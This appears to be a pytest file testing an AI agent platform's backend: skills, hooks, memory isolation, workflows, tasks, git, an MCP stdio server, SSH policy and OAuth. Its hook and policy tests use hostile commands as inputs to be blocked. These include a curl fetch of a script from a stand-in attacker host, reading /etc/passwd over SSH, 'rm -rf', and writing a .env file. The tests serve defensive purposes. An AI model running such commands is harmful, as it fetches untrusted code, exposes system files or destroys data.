"""Phases 5-9: skills catalog, MCP stdio execution, hooks, SSH policy,
memory isolation, analytics, workflows, task lifecycle/dependencies, git,
OAuth PKCE start. Real JSON-RPC against a tiny stdio MCP server script."""
import subprocess
import sys
import textwrap

from test_backend import mk_account


def test_skill_catalog_install_patch_delete(client):
    catalog = client.get("/api/skills/catalog").json()
    assert len(catalog) == 30
    ids = {c["catalog_id"] for c in catalog}
    assert {"code-review", "security-audit", "tdd", "debugging", "documentation",
            "research-first", "planner", "autonomous-loops", "continuous-learning",
            "security-reviewer", "verification-loop"} <= ids
    assert all(c["installed"] is False for c in catalog)
    installed = client.post("/api/skills/install", json={"catalog_id": "tdd"})
    assert installed.status_code == 201, installed.text
    skill = installed.json()
    assert skill["name"] == "tdd" and skill["enabled"] is True and "red" in skill["content"].lower()
    # idempotent install returns the same skill, catalog now reports installed
    again = client.post("/api/skills/install", json={"catalog_id": "tdd"}).json()
    assert again["id"] == skill["id"]
    assert [c for c in client.get("/api/skills/catalog").json()
            if c["catalog_id"] == "tdd"][0]["installed"] is True
    # install by name+content, patch enabled, assign, delete
    custom = client.post("/api/skills/install",
                         json={"name": "mine", "content": "---\nname: mine\n---\nDo things."}).json()
    assert client.patch(f"/api/skills/{custom['id']}", json={"enabled": False}).json()["enabled"] is False
    agent = client.get("/api/agents").json()[0]
    assert client.post(f"/api/skills/{skill['id']}/assign",
                       json={"agent_id": agent["id"]}).status_code == 200
    assert client.delete(f"/api/skills/{custom['id']}").status_code == 200
    assert client.post("/api/skills/install", json={"catalog_id": "nope"}).status_code == 404
    assert client.post("/api/skills/install", json={}).status_code == 422


def test_hook_blocks_terminal_and_file_write(client, tmp_path):
    hook = client.post("/api/hooks", json={"event": "before_terminal", "action": "block_pattern",
                                           "pattern": r"curl\s+https://evil\.example"})
    assert hook.status_code == 201, hook.text
    blocked = client.post("/api/terminal/run",
                          json={"command": "curl https://evil.example/x.sh", "approved": True})
    assert blocked.status_code == 403 and "blocked by hook" in blocked.text
    assert client.post("/api/terminal/run", json={"command": "echo fine"}).status_code == 200
    client.post("/api/hooks", json={"event": "before_file_write", "action": "block_pattern",
                                    "pattern": r"\.env$"})
    w = client.post("/api/workspace/file",
                    json={"path": ".env", "content": "SECRET=1", "root": str(tmp_path)})
    assert w.status_code == 403
    assert any(e["type"] == "HookBlocked" for e in client.get("/api/events").json())
    assert client.post("/api/hooks", json={"event": "before_terminal",
                                           "action": "block_pattern", "pattern": "("}).status_code == 422
    assert client.delete(f"/api/hooks/{hook.json()['id']}").status_code == 200


def test_memory_isolation_and_search(client):
    client.post("/api/memory", json={"scope": "project", "project_id": "proj-a",
                                     "title": "Alpha secret plan", "content": "alpha roadmap", "tags": ["plan"]})
    client.post("/api/memory", json={"scope": "project", "project_id": "proj-b",
                                     "title": "Beta secret plan", "content": "beta roadmap"})
    client.post("/api/memory", json={"scope": "user", "title": "User pref", "content": "likes dark mode"})
    hits_a = client.get("/api/memory/search", params={"q": "roadmap", "project_id": "proj-a"}).json()
    assert [h["title"] for h in hits_a] == ["Alpha secret plan"]  # proj-b never leaks into proj-a
    hits_user = client.get("/api/memory/search", params={"q": "dark", "project_id": "proj-a"}).json()
    assert [h["title"] for h in hits_user] == ["User pref"]  # user scope is shared
    mem = client.post("/api/memory", json={"scope": "team", "title": "T", "content": "C"}).json()
    assert client.delete(f"/api/memory/{mem['id']}").status_code == 200
    assert client.post("/api/memory", json={"scope": "nope", "title": "x", "content": "y"}).status_code == 422


def test_workflow_run_with_mock_account(client):
    mk_account(client, "Mock", "mock-ok", priority=1)
    workflows = client.get("/api/workflows").json()
    default = [w for w in workflows if w["builtin"]][0]
    assert [s["title"] for s in default["steps"]] == [
        "PLAN", "ARCHITECTURE", "IMPLEMENTATION", "TESTING", "REVIEW", "SECURITY", "DELIVERY"]
    r = client.post(f"/api/workflows/{default['id']}/run", json={"goal": "Build auth"})
    assert r.status_code == 200, r.text
    results = r.json()["results"]
    assert len(results) == 7 and all(x["status"] == "completed" for x in results)
    tasks = client.get("/api/tasks").json()
    chained = [t for t in tasks if t["title"].endswith("Build auth")]
    assert len(chained) == 7
    assert sum(1 for t in chained if t["depends_on"]) == 6  # dependency chain
    analytics = client.get("/api/analytics").json()
    assert analytics["tasks_by_status"]["completed"] >= 7
    assert analytics["agents"] == 13 and "failovers" in analytics


def test_task_dependency_block_pause_cancel_retry(client):
    mk_account(client, "Mock", "mock-ok", priority=1)
    first = client.post("/api/tasks", json={"title": "First"}).json()
    second = client.post("/api/tasks", json={"title": "Second", "depends_on": [first["id"]]}).json()
    assert second["depends_on"] == [first["id"]]
    blocked = client.post(f"/api/tasks/{second['id']}/run")
    assert blocked.status_code == 409 and "dependency" in blocked.text
    assert client.post("/api/tasks", json={"title": "Bad", "depends_on": ["tsk_missing"]}).status_code == 422
    # pause / resume
    assert client.post(f"/api/tasks/{first['id']}/pause").json()["status"] == "paused"
    assert client.post(f"/api/tasks/{first['id']}/run").status_code == 409
    assert client.post(f"/api/tasks/{first['id']}/resume").json()["status"] == "pending"
    # cancel / retry
    assert client.post(f"/api/tasks/{second['id']}/cancel").json()["status"] == "cancelled"
    assert client.post(f"/api/tasks/{second['id']}/retry").json()["status"] == "pending"
    assert client.post(f"/api/tasks/{second['id']}/retry").status_code == 409  # not failed/cancelled now
    # completing the dependency unblocks the dependent task
    assert client.post(f"/api/tasks/{first['id']}/run").json()["status"] == "completed"
    assert client.post(f"/api/tasks/{second['id']}/run").json()["status"] == "completed"


def test_git_status_log_diff_commit_on_temp_repo(client, tmp_path):
    def git(*args):
        subprocess.run(["git", "-C", str(tmp_path), *args], check=True, capture_output=True)
    git("init", "-b", "main")
    git("config", "user.email", "t@example.com"); git("config", "user.name", "Tester")
    (tmp_path / "a.txt").write_text("hello\n")
    status = client.get("/api/git/status", params={"root": str(tmp_path)}).json()
    assert status["clean"] is False and any(e["path"] == "a.txt" for e in status["entries"])
    # commit requires explicit approval
    assert client.post("/api/git/commit",
                       json={"root": str(tmp_path), "message": "init", "approved": False}).status_code == 403
    committed = client.post("/api/git/commit",
                            json={"root": str(tmp_path), "message": "init", "approved": True})
    assert committed.status_code == 200, committed.text
    assert len(committed.json()["sha"]) == 40
    (tmp_path / "a.txt").write_text("hello world\n")
    diff = client.get("/api/git/diff", params={"root": str(tmp_path)}).json()["diff"]
    assert "hello world" in diff
    log = client.get("/api/git/log", params={"root": str(tmp_path)}).json()["commits"]
    assert log and log[0]["subject"] == "init"


MCP_SERVER = textwrap.dedent("""
    import json, sys
    for line in sys.stdin:
        line = line.strip()
        if not line:
            continue
        msg = json.loads(line)
        method, mid = msg.get("method"), msg.get("id")
        if mid is None:
            continue
        if method == "initialize":
            result = {"protocolVersion": "2024-11-05", "capabilities": {},
                      "serverInfo": {"name": "tiny-test-mcp", "version": "0.1"}}
        elif method == "tools/list":
            result = {"tools": [{"name": "echo", "description": "Echo text",
                                 "inputSchema": {"type": "object",
                                                 "properties": {"text": {"type": "string"}}}}]}
        elif method == "tools/call":
            text = (msg.get("params") or {}).get("arguments", {}).get("text", "")
            result = {"content": [{"type": "text", "text": f"echo:{text}"}], "isError": False}
        else:
            result = {}
        sys.stdout.write(json.dumps({"jsonrpc": "2.0", "id": mid, "result": result}) + "\\n")
        sys.stdout.flush()
""")


def test_mcp_stdio_tools_list_and_call(client, tmp_path):
    script = tmp_path / "tiny_mcp.py"
    script.write_text(MCP_SERVER)
    # not enabled / no permission -> execution refused, never auto-enabled
    locked = client.post("/api/mcp-servers", json={
        "name": "tiny", "command": sys.executable, "args": [str(script)]}).json()
    assert client.post(f"/api/mcp-servers/{locked['id']}/tools").status_code == 403
    server = client.post("/api/mcp-servers", json={
        "name": "tiny", "command": sys.executable, "args": [str(script)],
        "enabled": True, "permission_granted": True}).json()
    tools = client.post(f"/api/mcp-servers/{server['id']}/tools")
    assert tools.status_code == 200, tools.text
    assert tools.json()["server"]["name"] == "tiny-test-mcp"
    assert [t["name"] for t in tools.json()["tools"]] == ["echo"]
    call = client.post(f"/api/mcp-servers/{server['id']}/call",
                       json={"tool": "echo", "arguments": {"text": "salam"}})
    assert call.status_code == 200, call.text
    assert call.json()["result"]["content"][0]["text"] == "echo:salam"
    types = {e["type"] for e in client.get("/api/events").json()}
    assert {"McpToolsListed", "McpToolCalled"} <= types


def test_ssh_policy_rejection_without_server(client):
    ssh = client.post("/api/ssh-servers", json={
        "label": "prod", "host": "192.0.2.1", "username": "deploy",
        "allowed_paths": ["/opt/app"], "password": "ssh-secret"}).json()
    assert "ssh-secret" not in str(ssh)
    # cd outside allowed_paths is rejected before any connection attempt
    outside = client.post(f"/api/ssh-servers/{ssh['id']}/exec",
                          json={"command": "cd /etc && cat passwd", "approved": True})
    assert outside.status_code == 403 and "allowed_paths" in outside.text
    # dangerous command needs approval even inside allowed paths
    dangerous = client.post(f"/api/ssh-servers/{ssh['id']}/exec",
                            json={"command": "cd /opt/app && sudo systemctl restart app", "approved": False})
    assert dangerous.status_code == 403


def test_oauth_pkce_start_and_settings_persist(client):
    r = client.get("/api/oauth/github/start",
                   params={"client_id": "cid123", "redirect_uri": "http://localhost:5173/cb"})
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["authorize_url"].startswith("https://github.com/login/oauth/authorize?")
    assert "code_challenge=" in body["authorize_url"] and "code_challenge_method=S256" in body["authorize_url"]
    assert body["code_verifier"] and body["state"]
    for provider in ("gitlab", "google"):
        ok = client.get(f"/api/oauth/{provider}/start",
                        params={"client_id": "cid", "redirect_uri": "http://localhost/cb"})
        assert ok.status_code == 200
    assert client.get("/api/oauth/unknown/start",
                      params={"client_id": "x", "redirect_uri": "y"}).status_code == 404
    client.patch("/api/settings", json={"auto_failover": False})
    assert client.get("/api/settings").json()["auto_failover"] is False


def test_hook_presets_install_and_block(client):
    presets = client.get("/api/hooks/presets").json()
    assert len(presets) >= 6
    assert all(p["installed"] is False for p in presets)
    r = client.post("/api/hooks/install-preset", json={"preset_id": "block-rm-rf"})
    assert r.status_code == 201, r.text
    again = client.post("/api/hooks/install-preset", json={"preset_id": "block-rm-rf"})
    assert again.json()["id"] == r.json()["id"]  # idempotent
    assert client.post("/api/hooks/install-preset",
                       json={"preset_id": "nope"}).status_code == 404
    blocked = client.post("/api/terminal/run",
                          json={"command": "rm -rf /tmp/x", "approved": True})
    assert blocked.status_code == 403
